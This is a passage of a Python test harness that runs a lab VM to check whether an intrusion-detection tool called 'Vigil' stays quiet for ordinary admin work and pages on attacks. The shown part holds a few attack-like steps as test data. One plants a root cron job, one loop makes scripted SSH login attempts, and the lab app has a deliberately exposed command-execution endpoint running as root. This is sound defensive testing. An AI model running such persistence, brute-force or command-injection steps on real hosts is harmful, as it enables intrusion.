        # An armed host lets no service write to hidden folders, and still has
        # to know the other one again.
        if lab.root(f"ssh-keygen -F '[10.0.2.2]:{SECOND}' -f /var/lib/vigil/node/known_hosts", check=False).returncode:
            raise Failed("web-1 does not remember the key of db-1")
        # What happens on one can be read on the other.
        vm("ssh", "echo '* * * * * root /srv/elsewhere' > /etc/cron.d/x")
        return bool(until(lambda: "/srv/elsewhere" in lab.root("vigil log db-1", check=False).stdout, 30))
    finally:
        vm("stop")
        run([HERE / "laptop.sh", "node"])


# Work, in an order in which it could happen.


@work("the owner edits a configuration file")
def _(lab):
    return lab.owner("echo 'worker_processes 2;' | sudo tee /etc/shop.conf").returncode == 0


@work("the owner installs a package")
def _(lab):
    return lab.owner("sudo DEBIAN_FRONTEND=noninteractive apt-get install -qq -y tree >/dev/null && tree --version", timeout=120).returncode == 0


@work("the system updates itself")
def _(lab):
    return lab.root("systemctl start apt-daily.service apt-daily-upgrade.service", timeout=180).returncode == 0


@work("the owner deploys a new version")
def _(lab):
    return lab.owner("sudo /root/shop.sh 2").returncode == 0 and "2" in lab.root("docker exec shop-web-1 cat /etc/version").stdout


@work("a pipeline in a container deploys a new version")
def _(lab):
    lab.root("/root/pipeline.sh deploy")
    return "3" in lab.root("docker exec shop-web-1 cat /etc/version").stdout


@work("an image is built")
def _(lab):
    return lab.owner("cd /tmp && printf 'FROM shop:1\\nRUN echo built > /etc/built\\n' > Dockerfile.x && sudo docker build -q -f Dockerfile.x .", timeout=120).returncode == 0


@work("an image build runs what it has just made")
def _(lab):
    return lab.owner("cd /tmp && printf 'FROM shop:1\\nRUN printf \"#!/bin/sh\\\\necho made\" > /made && chmod 755 /made && /made > /etc/made\\n' > Dockerfile.y "
                     "&& sudo docker build -q --no-cache -f Dockerfile.y .", timeout=120).returncode == 0


@work("the owner looks into a container")
def _(lab):
    return "uid=0" in lab.owner("sudo docker exec shop-web-1 sh -c id").stdout


@work("a container crashes and comes back")
def _(lab):
    lab.root("pkill -9 -x victim")
    return bool(until(lambda: "welcome" in lab.web("/").stdout, 40))


@work("the application does its everyday work")
def _(lab):
    return "20" in lab.web("/convert").stdout and "uid=0" in lab.web("/exec", 8081, c="id").stdout


@work("a certificate is renewed and the server told")
def _(lab):
    return lab.root("systemctl start renew.service", check=False).returncode == 0


@work("services write files while the owner edits settings")
def _(lab):
    # The number of a file that was replaced goes to the next new one. That
    # one must not be taken for a door.
    lab.root("install -d /var/lib/panel")
    lab.web("/exec", 8081, c="echo > /var/lib/panel/failed; (i=0; while [ $i -lt 3000 ]; do i=$((i+1)); "
            "echo $i > /var/lib/panel/$i || echo $i >> /var/lib/panel/failed; done) >/dev/null 2>&1 &")
    lab.owner("for i in $(seq 150); do sudo sh -c \"sed 's/^#.*/# $i/' /etc/sudoers.d/90-cloud-init-users > /etc/sudoers.d/.new && chmod 440 /etc/sudoers.d/.new "
              "&& mv /etc/sudoers.d/.new /etc/sudoers.d/90-cloud-init-users\"; done", check=True)
    time.sleep(1)
    return lab.root("cat /var/lib/panel/failed").stdout.strip() == "" and lab.root("ls /var/lib/panel | wc -l").stdout.strip() == "3001"


@work("Vigil keeps its own records")
def _(lab):
    # What it saves is no news. Writing that down would be the next thing to
    # save, without end.
    count = lambda: lab.vigil("log", "web-1", "--since", "3h", "--all").count(" vigil-sensor ")
    before = count()
    time.sleep(25)
    return count() == before


@work("logs are rotated")
def _(lab):
    return lab.root("systemctl start logrotate.service", check=False).returncode == 0


@work("the backup job runs from cron")
def _(lab):
    # It runs every minute, so a good one is never older than that.
    return "shop.tar" in lab.root("find /srv/backup -name shop.tar -mmin -1.2", check=False).stdout


@work("a tunnel account does its one job")
def _(lab):
    return "awake" in lab.robot().stdout


@work("the owner adds a key of their own")
def _(lab):
    return lab.owner("echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJC phone' >> ~/.ssh/authorized_keys").returncode == 0


@work("a night of break-in attempts")
def _(lab):
    lab.root("for i in $(seq 60); do ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=2 user$i@127.0.0.1 true 2>/dev/null & "
             "[ $((i % 10)) = 0 ] && wait; done; wait; true", timeout=120)
    return True


@work("the host restarts")
def _(lab):
    before = lab.root("cat /proc/sys/kernel/random/boot_id").stdout
    lab.owner("sudo systemctl reboot")
    for _ in range(90):
        time.sleep(1)
        now = lab.root("cat /proc/sys/kernel/random/boot_id && systemctl is-active vigil-sensor", check=False)
        if now.returncode == 0 and before not in now.stdout:
            back = time.time()
            break
    else:
        return False
    # The laptop has to find its way back by itself, or nobody is told of
    # anything from here on.
    for _ in range(90):
        host = lab.ask("status")["hosts"][0]
        heard = datetime.datetime.fromisoformat(host["heard"].get("at", "2000-01-01T00:00:00Z")).timestamp()
        if host["heard"]["linked"] and heard > back and "welcome" in lab.web("/").stdout:
            return True
        time.sleep(1)
    raise Failed("the laptop does not hear from the host any more")


# --------------------------------------------------------------------------


def wait_for_cron(lab, since):
    """The backup runs every minute. Wait until it did, after a given time."""
    for _ in range(75):
        if lab.root(f"find /srv/backup -name shop.tar -newermt @{since:.0f}", check=False).stdout.strip():
            return
        time.sleep(1)
    raise Failed("cron does not run the backup")


def ordinary_days(lab):
    """What this host does all the time."""
    lab.web("/convert")
    lab.web("/exec", 8081, c="id")
    lab.robot()
    lab.root("systemctl start renew.service logrotate.service nightly.service")


def prepare(lab, mode):
    """A host that has been doing its work for ten days."""
    for key in ("intruder", "robot"):
        if not (LAB / key).exists():
            run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", key, "-f", LAB / key], check=True)
    run([HERE / "laptop.sh", "stop"])
    lab.vm("start", check=True, timeout=150)
    for name, to in {"bin/victim": "/root/victim", "bin/probe": "/usr/bin/probe", "range/shop.sh": "/root/shop.sh",
                     "range/pipeline.sh": "/root/pipeline.sh", "range/host.sh": "/root/host.sh", "range/age.py": "/root/age.py"}.items():
        lab.vm("push", ROOT / name, to, check=True)
    keys = {name: (LAB / f"{name}.pub").read_text().strip() for name in ("intruder", "robot")}
    lab.root(f"/root/host.sh '{keys['intruder']}' '{keys['robot']}'")
    lab.root("/root/shop.sh 1; docker tag shop:1 good:1")
    run([HERE / "laptop.sh", "fresh"], check=True)
    welcome = lab.vigil("enroll", "web-1", "web-1", "--confirm")
    lab.recovery = re.search(r"Recovery code: (\S+)", welcome)[1]
    robot = run(["ssh-keygen", "-lf", LAB / "robot.pub"], check=True).stdout.split()[1]
    run([HERE / "laptop.sh", "node"], check=True)
    time.sleep(3)
    lab.vigil("key", "approve", robot, "tunnel", "--robot")

    lab.root("/root/pipeline.sh start")
    began = time.time()
    ordinary_days(lab)
    # A service does some things when it starts and others while it runs. Both
    # have to be seen before this host can count as known.
    time.sleep(max(0, STARTUP + 2 - (time.time() - began)))
    ordinary_days(lab)
    lab.root("/root/pipeline.sh work")
    wait_for_cron(lab, began + STARTUP)
    lab.root("python3 /root/age.py")
    undecided = [f"{i['Service']}: {i['Habit']['Kind']} {i['Habit']['What']}" for i in lab.ask("habits", "web-1") if i["State"] == "waiting"]
    if undecided:
        print("  needs the owner's word: " + "; ".join(undecided), flush=True)
    if mode != "rehearsing":
        lab.vigil("arm", "web-1", "--confirm")
    if mode == "laundering":
        lab.vigil("rehearse", "web-1", "program")
    time.sleep(2)
    for story in lab.waiting():
        lab.vigil("mine", story)
    time.sleep(1)


def judge_attack(lab, case, mode):
    began, known = time.time(), lab.waiting()
    worked = case["run"](lab)
    want = case[mode]
    heard, title = None, ""
    limit = 3 if want == "learned" else PATIENCE
    while time.time() - began < limit + 30:
        new = {i: s for i, s in lab.waiting().items() if i not in known}
        if new:
            heard, title = time.time() - began, "; ".join(sorted(titles(lab, new)))
            break
        if time.time() - began > limit:
            break
        time.sleep(0.3)
    for story in lab.waiting():
        lab.vigil("intruder", story)
    if want == "refused":
        ok = not worked and heard is not None
    elif want == "learned":
        ok = worked and heard is None
    else:
        ok = heard is not None
    return {"name": case["name"], "worked": worked, "paged": heard is not None, "seconds": heard and round(heard, 1), "title": title, "ok": ok}


def judge_laundering(lab, case):
    if case["prepare"]:
        lab.root(case["prepare"])
        time.sleep(0.5)
    said = lab.web("/exec", 8081, c=case["command"])
    worked = lab.root(case["check"], check=False).returncode == 0
    lab.root("rm -rf /var/lib/owned* /var/lib/tool /var/lib/disk /var/lib/k* /var/lib/py", check=False)
    waiting = lab.waiting()
    title = "; ".join(sorted(titles(lab, waiting)))
    for story in waiting:
        lab.vigil("intruder", story)
    return {"name": case["name"], "worked": worked, "paged": bool(waiting), "title": title, "ok": not worked,
            "said": (said.stdout + said.stderr).strip()[-300:]}


def judge_care(lab, case):
    worked = bool(case["run"](lab))
    for story in lab.waiting():
        lab.vigil("intruder", story)
    return {"name": case["name"], "worked": worked, "paged": False, "ok": worked}


def titles(lab, stories):
    for story in stories:
        first = lab.vigil("show", story).splitlines()[0]
        yield first


def judge_work(lab, case):
    known = lab.waiting()
    worked = case["run"](lab)
    time.sleep(4)
    new = {i: s for i, s in lab.waiting().items() if i not in known}
    told = list(titles(lab, new))
    for story in new:
        lab.vigil("mine", story)
    return {"name": case["name"], "worked": worked, "paged": bool(new), "title": "; ".join(told), "ok": worked and not new}


def spoken(kind, result):
    if not result["paged"]:
        return ""
    if kind == "work":
        return f", PAGED: {result['title']}"
    after = f" after {result['seconds']} s" if "seconds" in result else ""
    return f", paged{after}: {result['title']}"


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("mode", choices=list(PORTS))
    parser.add_argument("--only", default="")
    parser.add_argument("--keep", action="store_true", help="leave the machine running")
    options = parser.parse_args()
    lab = Lab(options.mode)
    began = time.time()
    print(f"a host that is {options.mode}", flush=True)
    kinds = {"laundering": ["laundering"], "care": ["care"]}.get(options.mode, ["work", "attacks"])
    results = {kind: [] for kind in kinds}
    try:
        prepare(lab, options.mode)
        print(f"  ready after {time.time() - began:.0f} s", flush=True)
        for kind, cases, judge in (("work", WORK, lambda c: judge_work(lab, c)), ("attacks", ATTACKS, lambda c: judge_attack(lab, c, options.mode)),
                                   ("laundering", LAUNDERING, lambda c: judge_laundering(lab, c)), ("care", CARE, lambda c: judge_care(lab, c))):
            if kind not in results:
                continue
            print(kind, flush=True)
            if kind == "attacks" and results["work"]:
                # The deploys are long ago when the attacks begin.
                lab.root("python3 /root/age.py")
                time.sleep(1)
            for case in cases:
                if options.only not in case["name"]:
                    continue
                try:
                    result = judge(case)
                except (Failed, subprocess.TimeoutExpired) as error:
                    result = {"name": case["name"], "ok": False, "error": str(error)[-600:]}
                    # The next case starts with nothing waiting.
                    for story in lab.waiting():
                        lab.vigil("intruder", story)
                results[kind].append(result)
                mark = "ok  " if result["ok"] else "FAIL"
                detail = result.get("error") or ("worked" if result["worked"] else "failed") + spoken(kind, result)
                print(f"  {mark} {case['name']}: {detail}", flush=True)
    finally:
        if not options.keep:
            run([HERE / "laptop.sh", "stop"])
            lab.vm("stop")
    passed = {kind: sum(r["ok"] for r in cases) for kind, cases in results.items()}
    print(", ".join(f"{kind} {passed[kind]}/{len(results[kind])}" for kind in results) + f", {time.time() - began:.0f} s")
    if not options.only:
        folder = HERE / "results"
        folder.mkdir(exist_ok=True)
        record = {"mode": options.mode, "day": datetime.date.today().isoformat(), "version": run([ROOT / "bin/vigil", "version"]).stdout.strip(), **results}
        (folder / f"{options.mode}.json").write_text(json.dumps(record, indent=1, ensure_ascii=False) + "\n")
    return 0 if all(r["ok"] for cases in results.values() for r in cases) else 1


if __name__ == "__main__":
    sys.exit(main())
